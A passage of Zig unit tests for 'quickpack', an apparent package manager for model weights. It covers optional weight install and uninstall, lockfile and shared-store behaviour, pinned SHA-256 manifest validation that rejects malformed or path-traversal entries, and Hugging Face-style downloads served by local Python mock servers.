    const bspec = cli_args.lookupCommand("build").?;
    try std.testing.expectEqual(cli_args.CommandId.build, bspec.id);
    var parsed = try cli_args.parseDispatch(a, bspec, &.{ "--endpoint", "cpu", "--", "-Doptimize=ReleaseFast", "extra arg" }, null);
    defer parsed.deinit(a);
    try std.testing.expectEqualStrings("cpu", parsed.get("--endpoint").?);
    try std.testing.expectEqual(@as(usize, 2), parsed.passthrough.items.len);
    try std.testing.expectEqualStrings("-Doptimize=ReleaseFast", parsed.passthrough.items[0]);
    try std.testing.expectEqualStrings("extra arg", parsed.passthrough.items[1]);
}

test "quickpack (#1456): optional weights skipped by default, selective install --weight (root & model), uninstall + store reclaim" {
    const a = std.testing.allocator;
    const io = std.testing.io;
    const cli_args = @import("cli_args.zig");
    const global_store = @import("global_store.zig");
    const resolution = @import("resolution.zig");

    // 0. CLI parsing for `qpk install --weight`, `qpk uninstall --weight`, and `qpk remove --weight`.
    {
        const ispec = cli_args.lookupCommand("install").?;
        var p1 = try cli_args.parseDispatch(a, ispec, &.{ "--weight", "qwen4-hint8", "--endpoint", "cpu" }, null);
        defer p1.deinit(a);
        try std.testing.expectEqualStrings("qwen4-hint8", p1.get("--weight").?);
        try std.testing.expectError(error.InvalidArgs, cli_args.parseDispatch(a, ispec, &.{ "--weight", "qwen4-hint8", "--frozen" }, null));

        const uspec = cli_args.lookupCommand("uninstall").?;
        var p2 = try cli_args.parseDispatch(a, uspec, &.{ "--weight", "qwen4-hint8", "--keep-cache" }, null);
        defer p2.deinit(a);
        try std.testing.expectEqualStrings("qwen4-hint8", p2.get("--weight").?);
        try std.testing.expect(p2.has("--keep-cache"));

        const rspec = cli_args.lookupCommand("remove").?;
        var p3 = try cli_args.parseDispatch(a, rspec, &.{ "--weight", "qwen4-hint8" }, null);
        defer p3.deinit(a);
        try std.testing.expectEqualStrings("qwen4-hint8", p3.get("--weight").?);
    }

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const tmp_abs = try tmp.dir.realPathFileAlloc(io, ".", a);
    defer a.free(tmp_abs);

    // Source fixtures: core_lib, req_w, opt_a, opt_b, model_w, and my_model (which declares optional model_w).
    try tmp.dir.createDirPath(io, "src/core_lib");
    try tmp.dir.writeFile(io, .{ .sub_path = "src/core_lib/lib.txt", .data = "core\n" });
    try tmp.dir.createDirPath(io, "src/req_w");
    try tmp.dir.writeFile(io, .{ .sub_path = "src/req_w/weights.bin", .data = "required-weights\n" });
    try tmp.dir.createDirPath(io, "src/opt_a");
    try tmp.dir.writeFile(io, .{ .sub_path = "src/opt_a/weights.bin", .data = "optional-a-weights\n" });
    try tmp.dir.createDirPath(io, "src/opt_b");
    try tmp.dir.writeFile(io, .{ .sub_path = "src/opt_b/weights.bin", .data = "optional-b-weights\n" });
    try tmp.dir.createDirPath(io, "src/model_w");
    try tmp.dir.writeFile(io, .{ .sub_path = "src/model_w/weights.bin", .data = "model-optional-weights\n" });
    try tmp.dir.createDirPath(io, "src/my_model");

    const model_w_abs = try std.fmt.allocPrint(a, "{s}/src/model_w", .{tmp_abs});
    defer a.free(model_w_abs);
    const model_yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: my_model
        \\  kind: model
        \\  version: 0.1.0
        \\weights:
        \\  model_w:
        \\    source: path
        \\    path: {s}
        \\    optional: true
        \\    size: 12 GiB
        \\
    , .{model_w_abs});
    defer a.free(model_yaml);
    try tmp.dir.writeFile(io, .{ .sub_path = "src/my_model/quickpack.yaml", .data = model_yaml });

    try tmp.dir.createDirPath(io, "proj");
    const proj_yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: opt-weight-app
        \\  version: 0.1.0
        \\libs:
        \\  core_lib:
        \\    source: path
        \\    path: {s}/src/core_lib
        \\models:
        \\  my_model:
        \\    source: path
        \\    path: {s}/src/my_model
        \\weights:
        \\  req_w:
        \\    source: path
        \\    path: {s}/src/req_w
        \\  opt_a:
        \\    source: path
        \\    path: {s}/src/opt_a
        \\    optional: true
        \\    size: 24 GiB
        \\  opt_b:
        \\    source: path
        \\    path: {s}/src/opt_b
        \\    optional: true
        \\    size: 16106127360
        \\
    , .{ tmp_abs, tmp_abs, tmp_abs, tmp_abs, tmp_abs });
    defer a.free(proj_yaml);
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/quickpack.yaml", .data = proj_yaml });

    const qpk_home = try std.fmt.allocPrint(a, "{s}/qpk-home", .{tmp_abs});
    defer a.free(qpk_home);
    const home_env: @import("home_env.zig").HomeEnv = .{ .quickpack_home = qpk_home };
    const triple: manifest.TargetTriple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" };

    const orig_cwd = try std.process.currentPathAlloc(io, a);
    defer a.free(orig_cwd);
    const proj_abs = try std.fmt.allocPrint(a, "{s}/proj", .{tmp_abs});
    defer a.free(proj_abs);
    try fsopen.changeDirPath(a, proj_abs);
    defer fsopen.changeDirPath(a, orig_cwd) catch {};

    var m = try manifest.Manifest.parseFromYaml(a, proj_yaml);
    defer m.deinit();
    const inputs = try resolution.prepare(&m);

    // 1. Default full install skips opt_a, opt_b, and model_w; installs core_lib, req_w, my_model.
    var lf = manifest.Lockfile.init(a);
    defer lf.deinit();
    _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "cpu", .{
        .allow_resolution = true,
        .target_triple = triple,
        .use_shared_store = true,
        .inputs_digest = inputs,
        .home_env = home_env,
    });
    const sec1 = lf.sectionFor(triple).?;
    try std.testing.expect(sec1.resolution != null);
    try std.testing.expect(sec1.findEntry("core_lib") != null);
    try std.testing.expect(sec1.findEntry("req_w") != null);
    try std.testing.expect(sec1.findEntry("my_model") != null);
    try std.testing.expect(sec1.findEntry("opt_a") == null);
    try std.testing.expect(sec1.findEntry("opt_b") == null);
    try std.testing.expect(sec1.findEntry("model_w") == null);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, ".quickpack/weights/opt_a/weights.bin", .{}));
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, ".quickpack/weights/model_w/weights.bin", .{}));

    // Frozen fingerprint + preflight pass with optional weights absent.
    const fp1 = try resolution.checkFingerprint(&lf, &m, triple, null, "test");
    try std.testing.expectEqual(resolution.Replay.warm, try resolution.preflight(io, &lf, fp1.section, &m, triple, fp1.expected, false, home_env, false));

    // 2. Selective install: root optional weight `opt_a` and model-declared optional weight `model_w`.
    try std.testing.expectError(error.UnknownDependency, fetcher.resolveDeclaredWeightForInstall(a, io, &m, &lf, triple, "no_such_weight"));
    try std.testing.expectError(error.InvalidKind, fetcher.resolveDeclaredWeightForInstall(a, io, &m, &lf, triple, "core_lib"));

    {
        var rw_a = try fetcher.resolveDeclaredWeightForInstall(a, io, &m, &lf, triple, "opt_a");
        defer rw_a.deinit(a);
        try std.testing.expect(!rw_a.is_transitive);
        _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "cpu", .{
            .allow_resolution = true,
            .install_weight = rw_a.asSelected(),
            .preserve_section_build_mode = true,
            .target_triple = triple,
            .use_shared_store = true,
            .inputs_digest = inputs,
            .home_env = home_env,
        });
    }
    {
        var rw_m = try fetcher.resolveDeclaredWeightForInstall(a, io, &m, &lf, triple, "model_w");
        defer rw_m.deinit(a);
        try std.testing.expect(rw_m.is_transitive);
        try std.testing.expectEqualStrings("my_model", rw_m.requester_from);
        _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "cpu", .{
            .allow_resolution = true,
            .install_weight = rw_m.asSelected(),
            .preserve_section_build_mode = true,
            .target_triple = triple,
            .use_shared_store = true,
            .inputs_digest = inputs,
            .home_env = home_env,
        });
    }

    const sec2 = lf.sectionFor(triple).?;
    try std.testing.expect(sec2.resolution != null);
    try std.testing.expect(sec2.findEntry("opt_a") != null);
    try std.testing.expect(sec2.findEntry("model_w") != null);
    try std.testing.expect(sec2.findEntry("opt_b") == null);
    _ = try std.Io.Dir.cwd().statFile(io, ".quickpack/weights/opt_a/weights.bin", .{});
    _ = try std.Io.Dir.cwd().statFile(io, ".quickpack/weights/model_w/weights.bin", .{});

    const fp2 = try resolution.checkFingerprint(&lf, &m, triple, null, "test");
    try std.testing.expectEqual(resolution.Replay.warm, try resolution.preflight(io, &lf, fp2.section, &m, triple, fp2.expected, false, home_env, false));

    // Re-running plain full `qpk install` preserves already-locked optional weights and still skips `opt_b`.
    _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "cpu", .{
        .allow_resolution = false,
        .target_triple = triple,
        .use_shared_store = true,
        .inputs_digest = inputs,
        .home_env = home_env,
    });
    const sec3 = lf.sectionFor(triple).?;
    try std.testing.expect(sec3.findEntry("opt_a") != null);
    try std.testing.expect(sec3.findEntry("model_w") != null);
    try std.testing.expect(sec3.findEntry("opt_b") == null);

    // 3. Uninstall `model_w`: removes .quickpack/weights/model_w + lock entry, keeps manifests intact,
    //    purges history clones, and reclaims `$QUICKPACK_HOME/store/src/<model_w_sha>` while keeping `opt_a`.
    const model_w_raw = sec3.findEntry("model_w").?.prepared_sha256.?;
    const model_w_hex: [64]u8 = model_w_raw[manifest.TREE_DIGEST_PREFIX.len..][0..64].*;
    const opt_a_raw = sec3.findEntry("opt_a").?.prepared_sha256.?;
    const opt_a_hex: [64]u8 = opt_a_raw[manifest.TREE_DIGEST_PREFIX.len..][0..64].*;

    _ = try fetcher.installTransactional(a, io, &m, &lf, &.{}, "cpu", .{
        .remove_weight = "model_w",
        .preserve_section_build_mode = true,
        .allow_resolution = false,
        .target_triple = triple,
        .use_shared_store = true,
        .inputs_digest = inputs,
        .home_env = home_env,
    });
    _ = try @import("history.zig").drop(a, io, "model_w");
    const rec_m = try global_store.tryReclaimSrcIfUnreferenced(a, home_env, &model_w_hex);
    try std.testing.expectEqual(global_store.ReclaimOutcome.reclaimed, rec_m);
    const rec_a = try global_store.tryReclaimSrcIfUnreferenced(a, home_env, &opt_a_hex);
    try std.testing.expectEqual(global_store.ReclaimOutcome.still_referenced, rec_a);

    const sec4 = lf.sectionFor(triple).?;
    try std.testing.expect(sec4.resolution != null);
    try std.testing.expect(sec4.findEntry("model_w") == null);
    try std.testing.expect(sec4.findEntry("opt_a") != null);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, ".quickpack/weights/model_w/weights.bin", .{}));
    _ = try std.Io.Dir.cwd().statFile(io, ".quickpack/weights/opt_a/weights.bin", .{});

    // Manifests still contain their `optional: true` catalog intact, and frozen verification passes.
    const fp4 = try resolution.checkFingerprint(&lf, &m, triple, null, "test");
    try std.testing.expectEqual(resolution.Replay.warm, try resolution.preflight(io, &lf, fp4.section, &m, triple, fp4.expected, false, home_env, false));

    // 4. Project containing ONLY optional weights installs cleanly with 0 packages (no UnsupportedEndpoint).
    try tmp.dir.createDirPath(io, "only_opt");
    const only_opt_yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: weights-catalog
        \\  version: 0.1.0
        \\weights:
        \\  opt_a:
        \\    source: path
        \\    path: {s}/src/opt_a
        \\    optional: true
        \\
    , .{tmp_abs});
    defer a.free(only_opt_yaml);
    try tmp.dir.writeFile(io, .{ .sub_path = "only_opt/quickpack.yaml", .data = only_opt_yaml });
    const only_opt_abs = try std.fmt.allocPrint(a, "{s}/only_opt", .{tmp_abs});
    defer a.free(only_opt_abs);
    try fsopen.changeDirPath(a, only_opt_abs);
    var m_only = try manifest.Manifest.parseFromYaml(a, only_opt_yaml);
    defer m_only.deinit();
    var lf_only = manifest.Lockfile.init(a);
    defer lf_only.deinit();
    const only_inputs = try resolution.prepare(&m_only);
    const n_only = try fetcher.installTransactional(a, io, &m_only, &lf_only, &.{}, "cpu", .{
        .allow_resolution = true,
        .target_triple = triple,
        .use_shared_store = true,
        .inputs_digest = only_inputs,
        .home_env = home_env,
    });
    try std.testing.expectEqual(@as(usize, 0), n_only);
    try std.testing.expect(lf_only.sectionFor(triple).?.resolution != null);
}

test "two weight packs from Hugging Face share one table: one download, and it goes with the last pack" {
    const gpa = std.testing.allocator;
    const io = std.testing.io;
    var arena = std.heap.ArenaAllocator.init(gpa);
    defer arena.deinit();
    const a = arena.allocator();
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try tmp.dir.realPathFileAlloc(io, ".", a);

    const commit = "abababababababababababababababababababab";
    const table_bytes = "\x02\x00\x00\x00\x00\x00\x00\x00{}table rows";
    var table_digest: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(table_bytes, &table_digest, .{});
    try tmp.dir.createDirPath(io, "repos/org/NGRAM-TABLE");
    try tmp.dir.writeFile(io, .{ .sub_path = "repos/org/NGRAM-TABLE/rows.safetensors", .data = table_bytes });
    const table = try std.fmt.allocPrint(a,
        \\  NGRAM-TABLE:
        \\    source: hf://org/NGRAM-TABLE@{s}
        \\    files:
        \\      rows.safetensors: {s}
        \\
    , .{ commit, std.fmt.bytesToHex(table_digest, .lower) });
    // Nothing asks for `extra`, and the server does not have it.
    const pack_yaml = try std.fmt.allocPrint(a,
        \\package:
        \\  name: pack
        \\  version: 0.1.0
        \\  kind: weight
        \\weights:
        \\{s}  extra:
        \\    source: hf://org/extra@{s}
        \\    optional: true
        \\
    , .{ table, commit });
    for ([_][]const u8{ "pack-a", "pack-b" }) |name| {
        const dir = try std.fmt.allocPrint(a, "repos/org/{s}", .{name});
        try tmp.dir.createDirPath(io, dir);
        try tmp.dir.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/quickpack.yaml", .{dir}), .data = pack_yaml });
        try tmp.dir.writeFile(io, .{ .sub_path = try std.fmt.allocPrint(a, "{s}/config.json", .{dir}), .data = try std.fmt.allocPrint(a, "{{\"name\":\"{s}\"}}\n", .{name}) });
    }

    // Serves the folders below `repos/` like Hugging Face, and writes each request into a file.
    try tmp.dir.writeFile(io, .{ .sub_path = "server.py", .data =
        \\import http.server, json, os, sys
        \\from pathlib import Path
        \\root = Path(sys.argv[2])
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    def log_message(self, *args): pass
        \\    def do_GET(self):
        \\        with (root / "requests").open("a") as f: f.write(self.path + "\n")
        \\        parts = self.path.split("?")[0].strip("/").split("/")
        \\        body = None
        \\        if parts[:2] == ["api", "models"]:
        \\            repo = root / "repos" / parts[2] / parts[3]
        \\            body = json.dumps([{"type": "file", "path": p.name, "size": p.stat().st_size} for p in repo.iterdir()]).encode()
        \\        elif len(parts) == 5 and parts[2] == "resolve":
        \\            body = (root / "repos" / parts[0] / parts[1] / parts[4]).read_bytes()
        \\        self.send_response(404 if body is None else 200)
        \\        self.send_header("Content-Length", str(len(body or b"")))
        \\        self.end_headers()
        \\        self.wfile.write(body or b"")
        \\srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        \\with open(sys.argv[1] + ".tmp", "w") as f: f.write(str(srv.server_address[1]) + "\n")
        \\os.replace(sys.argv[1] + ".tmp", sys.argv[1])
        \\srv.serve_forever()
        \\
    });
    const port_file = try std.fmt.allocPrint(a, "{s}/port", .{root});
    var server = try std.process.spawn(io, .{
        .argv = &.{ "python3", try std.fmt.allocPrint(a, "{s}/server.py", .{root}), port_file, root },
        .stdout = .ignore,
        .stderr = .ignore,
    });
    defer server.kill(io);
    const base_url = try std.fmt.allocPrint(a, "http://127.0.0.1:{d}", .{try test_port.waitForPortFile(a, io, port_file)});

    const home_env: home_env_mod.HomeEnv = .{ .quickpack_home = try std.fmt.allocPrint(a, "{s}/home", .{root}) };
    const triple: manifest.TargetTriple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" };
    const orig_cwd = try std.process.currentPathAlloc(io, a);
    defer fsopen.changeDirPath(gpa, orig_cwd) catch {};

    const none = "package:\n  name: app\n  version: 0.1.0\n";
    const only_a = none ++ "weights:\n  pack-a:\n    source: hf://org/pack-a@" ++ commit ++ "\n";
    const pack_b = "  pack-b:\n    source: hf://org/pack-b@" ++ commit ++ "\n";
    const steps = [_]struct {
        new_project: ?[]const u8 = null,
        /// The new project has the lock of the one before.
        with_lock: bool = false,
        yaml: []const u8,
        add: ?[]const u8 = null,
        remove: ?[]const u8 = null,
        installed: []const []const u8,
        table_downloads: usize = 1,
    }{
        .{ .new_project = "proj", .yaml = only_a, .add = "pack-a", .installed = &.{ "NGRAM-TABLE", "pack-a" } },
        // The project names the table too, and then no longer.
        .{ .yaml = try std.mem.concat(a, u8, &.{ only_a, table }), .add = "NGRAM-TABLE", .installed = &.{ "NGRAM-TABLE", "pack-a" } },
        .{ .yaml = only_a, .remove = "NGRAM-TABLE", .installed = &.{ "NGRAM-TABLE", "pack-a" } },
        .{ .yaml = only_a ++ pack_b, .add = "pack-b", .installed = &.{ "NGRAM-TABLE", "pack-a", "pack-b" } },
        .{ .yaml = none ++ "weights:\n" ++ pack_b, .remove = "pack-a", .installed = &.{ "NGRAM-TABLE", "pack-b" } },
        .{ .yaml = none, .remove = "pack-b", .installed = &.{} },
        // The lock of a new project has no digest to find the table in the shared store (#1968).
        .{ .new_project = "other", .yaml = only_a, .add = "pack-a", .installed = &.{ "NGRAM-TABLE", "pack-a" }, .table_downloads = 2 },
        // With a lock it finds the table there, although qpk adapted it (#2287).
        .{ .new_project = "locked", .with_lock = true, .yaml = only_a, .installed = &.{ "NGRAM-TABLE", "pack-a" }, .table_downloads = 2 },
    };
    var lf = manifest.Lockfile.init(gpa);
    defer lf.deinit();
    for (steps) |step| {
        if (step.new_project) |dir| {
            try tmp.dir.createDirPath(io, dir);
            try fsopen.changeDirPath(a, try std.fmt.allocPrint(a, "{s}/{s}", .{ root, dir }));
            if (step.with_lock) {
                try std.testing.expectEqualStrings("raw_asset", lf.sectionFor(triple).?.findEntry("NGRAM-TABLE").?.adapter.?);
                try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = manifest.LOCK_FILE, .data = try lf.serialize(a) });
            } else {
                lf.deinit();
                lf = manifest.Lockfile.init(gpa);
            }
        }
        try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = manifest.MANIFEST_FILE, .data = step.yaml });
        var m = try manifest.Manifest.parseFromYaml(gpa, step.yaml);
        defer m.deinit();
        const filter: []const []const u8 = if (step.add) |name| &.{name} else &.{};
        _ = try fetcher.installTransactional(gpa, io, &m, &lf, filter, "cpu", .{
            .allow_resolution = step.add != null,
            .remove_root = step.remove,
            .target_triple = triple,
            .use_shared_store = true,
            .inputs_digest = try resolution_mod.prepare(&m),
            .home_env = home_env,
            .hf_api_base = base_url,
        });
        const sec = lf.sectionFor(triple).?;
        try std.testing.expectEqual(step.installed.len, sec.entries.items.len);
        for ([_][]const u8{ "NGRAM-TABLE", "pack-a", "pack-b" }) |name| {
            const file = if (std.mem.eql(u8, name, "NGRAM-TABLE")) "rows.safetensors" else "config.json";
            const path = try std.fmt.allocPrint(a, ".quickpack/weights/{s}/{s}", .{ name, file });
            const wanted = for (step.installed) |i| {
                if (std.mem.eql(u8, i, name)) break true;
            } else false;
            try std.testing.expectEqual(wanted, sec.findEntry(name) != null);
            if (std.Io.Dir.cwd().statFile(io, path, .{})) |_| try std.testing.expect(wanted) else |err| {
                if (wanted or err != error.FileNotFound) return err;
            }
        }
        const needs_table = sec.weightPackThatNeeds("NGRAM-TABLE");
        try std.testing.expectEqual(step.installed.len > 0, needs_table != null);
        try std.testing.expect(sec.weightPackThatNeeds("pack-a") == null);
        const requests = try tmp.dir.readFileAlloc(io, "requests", a, .limited(1 << 16));
        try std.testing.expectEqual(step.table_downloads, std.mem.count(u8, requests, "/org/NGRAM-TABLE/resolve/"));
    }
}

test "quickpack.manifest: unified files map pins main-repo SHA-256 and extra HF files, round-trips, hashes base identity, and fails closed" {
    const a = std.testing.allocator;
    const sha_cfg = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const sha_wt = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    const sha_tok = "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc";
    const rev_main = "1111111111111111111111111111111111111111";
    const rev_extra = "2222222222222222222222222222222222222222";

    const yaml_src =
        \\package:
        \\  name: pinned-weights-demo
        \\  version: 0.1.0
        \\weights:
        \\  oq4e:
        \\    source: hf://org/model-oq4e@1111111111111111111111111111111111111111
        \\    optional: true
        \\    files:
        \\      config.json: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\      model.safetensors: bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
        \\      tokenizer.json:
        \\        source: hf://org/model-hint4l@2222222222222222222222222222222222222222
        \\        sha256: cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc
        \\        path: sub/tokenizer.json
        \\
    ;

    var m = try manifest.Manifest.parseFromYaml(a, yaml_src);
    defer m.deinit();
    try std.testing.expectEqual(@as(usize, 1), m.deps.items.len);
    const dep = &m.deps.items[0];
    try std.testing.expectEqual(manifest.SourceKind.hf, dep.source);
    try std.testing.expectEqualStrings(rev_main, dep.rev.?);
    try std.testing.expectEqual(@as(usize, 0), dep.files.items.len);
    try std.testing.expectEqual(@as(usize, 3), dep.pinned_files.items.len);

    // Round-trip through serialize -> parseFromYaml preserves all pinned & extra entries.
    const serialized = try m.serialize(a);
    defer a.free(serialized);
    var m2 = try manifest.Manifest.parseFromYaml(a, serialized);
    defer m2.deinit();
    const dep2 = &m2.deps.items[0];
    try std.testing.expectEqual(@as(usize, 3), dep2.pinned_files.items.len);

    var found_cfg = false;
    var found_wt = false;
    var found_tok = false;
    for (dep2.pinned_files.items) |pf| {
        if (std.mem.eql(u8, pf.dest, "config.json")) {
            found_cfg = true;
            try std.testing.expectEqualStrings(sha_cfg, &pf.sha256);
            try std.testing.expect(pf.source_repo == null);
        } else if (std.mem.eql(u8, pf.dest, "model.safetensors")) {
            found_wt = true;
            try std.testing.expectEqualStrings(sha_wt, &pf.sha256);
            try std.testing.expect(pf.source_repo == null);
        } else if (std.mem.eql(u8, pf.dest, "tokenizer.json")) {
            found_tok = true;
            try std.testing.expectEqualStrings(sha_tok, &pf.sha256);
            try std.testing.expectEqualStrings("org/model-hint4l", pf.source_repo.?);
            try std.testing.expectEqualStrings(rev_extra, pf.source_rev.?);
            try std.testing.expectEqualStrings("sub/tokenizer.json", pf.source_path.?);
        }
    }
    try std.testing.expect(found_cfg and found_wt and found_tok);

    // Base identity matches after round-trip and changes when any pin or extra source changes.
    const id1 = try manifest.baseIdentitySha256(a, dep);
    defer a.free(id1);
    const id2 = try manifest.baseIdentitySha256(a, dep2);
    defer a.free(id2);
    try std.testing.expectEqualStrings(id1, id2);

    var mutated = try dep.clone(a);
    defer mutated.deinit(a);
    mutated.pinned_files.items[0].sha256[0] = 'd';
    const id_mut = try manifest.baseIdentitySha256(a, &mutated);
    defer a.free(id_mut);
    try std.testing.expect(!std.mem.eql(u8, id1, id_mut));

    // Negative cases: fail closed on invalid forms.
    const bad_cases = [_][]const u8{
        // Map `files:` on non-hf source
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\dependencies:
        \\  k:
        \\    source: github:org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      a.txt: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
        ,
        // Empty `files: {}`
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files: {}
        \\
        ,
        // Invalid SHA-256 length
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      config.json: deadbeef
        \\
        ,
        // Path traversal destination
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      ../escape.json: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
        ,
        // Glob wildcard inside pinned map
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      "*.safetensors": aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
        ,
        // Overlapping file & directory prefix
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      sub: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\      sub/file.bin: bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
        \\
        ,
        // Floating ref in extra-file source (must be 40-hex commit SHA)
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      tokenizer.json:
        \\        source: hf://org/other@main
        \\        sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
        ,
        // Non-HF URL in extra-file source
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      tokenizer.json:
        \\        source: https://example.com/tokenizer.json
        \\        sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
        ,
        // Unknown key in extra-file map
        \\package:
        \\  name: bad
        \\  version: 0.1.0
        \\weights:
        \\  w:
        \\    source: hf://org/repo@1111111111111111111111111111111111111111
        \\    files:
        \\      tokenizer.json:
        \\        source: hf://org/other@2222222222222222222222222222222222222222
        \\        sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\        extra_bad: true
        \\
        ,
    };
    for (bad_cases) |bad_yaml| {
        try std.testing.expect(manifest.Manifest.parseFromYaml(a, bad_yaml) == error.InvalidManifest or
            manifest.Manifest.parseFromYaml(a, bad_yaml) == error.InvalidSha256);
    }
}

test "quickpack.fetcher: HF resumable downloads (Range resume, mid-pack skip, 416/corrupt reset), per-file SHA-256, extra-file overlay, and optional --weight flow" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root2 = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(root2);

    const commit_main = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const commit_tok = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

    // Build a valid 64 KiB `.safetensors` payload (8-byte LE header len + `{}` JSON + raw bytes).
    var weight_bytes: [65536]u8 = undefined;
    std.mem.writeInt(u64, weight_bytes[0..8], 2, .little);
    weight_bytes[8] = '{';
    weight_bytes[9] = '}';
    for (weight_bytes[10..], 10..) |*b, i| b.* = @truncate((i * 31 + 17) & 0xff);
    var weight_digest_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(&weight_bytes, &weight_digest_raw, .{});
    const weight_sha = std.fmt.bytesToHex(weight_digest_raw, .lower);

    const config_bytes = "{\"model_type\":\"qwen4_demo\",\"hidden_size\":1024}\n";
    var config_digest_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(config_bytes, &config_digest_raw, .{});
    const config_sha = std.fmt.bytesToHex(config_digest_raw, .lower);

    const tok_bytes = "{\"version\":\"1.0\",\"model\":{\"vocab\":{\"hello\":0,\"world\":1}}}\n";
    var tok_digest_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(tok_bytes, &tok_digest_raw, .{});
    const tok_sha = std.fmt.bytesToHex(tok_digest_raw, .lower);

    const port_file = try std.fmt.allocPrint(alloc, "{s}/port.txt", .{root2});
    defer alloc.free(port_file);
    const server_py = try std.fmt.allocPrint(alloc, "{s}/hf_resume_srv.py", .{root2});
    defer alloc.free(server_py);

    const py_code = try std.fmt.allocPrint(alloc,
        \\import http.server, json, os, sys, threading
        \\
        \\COMMIT_MAIN = "{s}"
        \\COMMIT_TOK = "{s}"
        \\WEIGHT_BYTES = (2).to_bytes(8, "little") + b"{{}}" + bytes((i * 31 + 17) & 0xff for i in range(10, 65536))
        \\WEIGHT_SHA = "{s}"
        \\CONFIG_BYTES = b'{s}'
        \\TOK_BYTES = b'{s}'
        \\UNWANTED_BYTES = b'unpinned-payload-must-never-be-downloaded'
        \\
        \\STATE = {{
        \\    "drop_weight_at": None,   # int offset to truncate+close TCP on non-Range GET
        \\    "fail_config_404": False,
        \\    "tamper_config": False,
        \\    "tamper_tok": False,
        \\    "log": [],
        \\}}
        \\LOCK = threading.Lock()
        \\
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    protocol_version = "HTTP/1.1"
        \\    def log_message(self, *args): pass
        \\    def _send_json(self, obj, code=200):
        \\        body = json.dumps(obj).encode()
        \\        self.send_response(code)
        \\        self.send_header("Content-Type", "application/json")
        \\        self.send_header("Content-Length", str(len(body)))
        \\        self.end_headers()
        \\        self.wfile.write(body)
        \\    def _serve_bytes(self, data, allow_drop=False):
        \\        rng = self.headers.get("Range")
        \\        with LOCK:
